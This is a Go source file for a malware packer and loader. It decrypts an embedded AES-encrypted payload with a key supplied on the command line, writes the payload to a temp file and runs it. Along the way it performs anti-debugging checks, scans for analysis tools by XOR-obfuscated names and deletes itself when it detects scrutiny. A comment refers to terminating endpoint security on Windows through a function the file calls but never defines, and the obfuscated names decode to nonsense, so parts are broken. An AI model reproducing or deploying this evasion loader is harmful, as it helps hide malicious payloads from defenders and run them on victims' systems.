package main

import (
	"crypto/aes"
	"crypto/cipher"
	_ "embed"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"
)

//go:embed encrypted_payload.bin
var encryptedPayload []byte

var packerKey string // Set via command-line argument

const xorKey = 0x5A

func deobfuscateString(s string) string {
	res := make([]byte, len(s))
	for i, b := range []byte(s) {
		res[i] = b ^ xorKey
	}
	return string(res)
}

func antiDebugCheck() {
	start := time.Now()
	time.Sleep(1 * time.Millisecond)
	if time.Since(start) > 10*time.Millisecond {
		fmt.Println("[Anti-Debug] Timing check failed")
		selfDestruct()
	}

	if runtime.GOOS != "windows" {
		if isBeingTraced() {
			fmt.Println("[Anti-Debug] Tracer detected")
			selfDestruct()
		}
	} else {
		windowsAntiDebugCheck() // Call Windows-specific checks and EDR termination
	}

	if isProcessRunning(deobfuscateString("\x31\x3e\x34\x24\x3d")) || isProcessRunning(deobfuscateString("\x37\x32\x25\x27")) {
		fmt.Println("[Anti-Debug] Analysis tools detected")
		selfDestruct()
	}
}

func isProcessRunning(processName string) bool {
	if runtime.GOOS == "windows" {
		cmd := exec.Command("tasklist")
		output, _ := cmd.Output()
		return strings.Contains(strings.ToLower(string(output)), strings.ToLower(processName))
	} else {
		cmd := exec.Command("ps", "aux")
		output, _ := cmd.Output()
		return strings.Contains(strings.ToLower(string(output)), strings.ToLower(processName))
	}
}

func isBeingTraced() bool {
	if runtime.GOOS == "linux" {
		data, err := os.ReadFile("/proc/self/status")
		if err != nil {
			return false
		}
		lines := strings.Split(string(data), "\n")
		for _, line := range lines {
			if strings.HasPrefix(line, "TracerPid:") {
				fields := strings.Fields(line)
				if len(fields) > 1 && fields[1] != "0" {
					return true
				}
			}
		}
	}
	return false
}

func selfDestruct() {
	self, _ := os.Executable()
	os.Remove(self)
	os.Exit(1)
}

func unpackPayload(encrypted []byte, key []byte) ([]byte, error) {
	if len(encrypted) < aes.BlockSize {
		return nil, fmt.Errorf("invalid encrypted payload")
	}
	iv := encrypted[:aes.BlockSize]
	ciphertext := encrypted[aes.BlockSize:]

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	if len(ciphertext)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("ciphertext not padded correctly")
	}
	decrypted := make([]byte, len(ciphertext))
	cbc := cipher.NewCBCDecrypter(block, iv)
	cbc.CryptBlocks(decrypted, ciphertext)

	padding := int(decrypted[len(decrypted)-1])
	if padding > aes.BlockSize || padding == 0 {
		return nil, fmt.Errorf("invalid padding")
	}
	return decrypted[:len(decrypted)-padding], nil
}

func main() {
	antiDebugCheck()

	if len(os.Args) < 2 {
		fmt.Println("Usage: ./malware <hex-encoded-packer-key>")
		selfDestruct()
	}

	packerKey = os.Args[1]
	keyBytes, err := hex.DecodeString(packerKey)
	if err != nil {
		fmt.Println("Invalid hex key:", err)
		selfDestruct()
	}
	if len(keyBytes) != 16 && len(keyBytes) != 24 && len(keyBytes) != 32 {
		fmt.Println("Packer key must be 16, 24, or 32 bytes (32, 48, or 64 hex chars)")
		selfDestruct()
	}

	payload, err := unpackPayload(encryptedPayload, keyBytes)
	if err != nil {
		fmt.Println("Failed to decrypt payload:", err)
		selfDestruct()
	}

	tempFile := os.TempDir() + "/payload.bin"
	if err := os.WriteFile(tempFile, payload, 0700); err != nil {
		fmt.Println("Failed to write payload:", err)
		selfDestruct()
	}

	// Execute payload and relay output
	cmd := exec.Command(tempFile, packerKey)
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr

	if err := cmd.Run(); err != nil {
		fmt.Println("Failed to execute payload:", err)
		os.Remove(tempFile)
		selfDestruct()
	}

	os.Remove(tempFile)
}
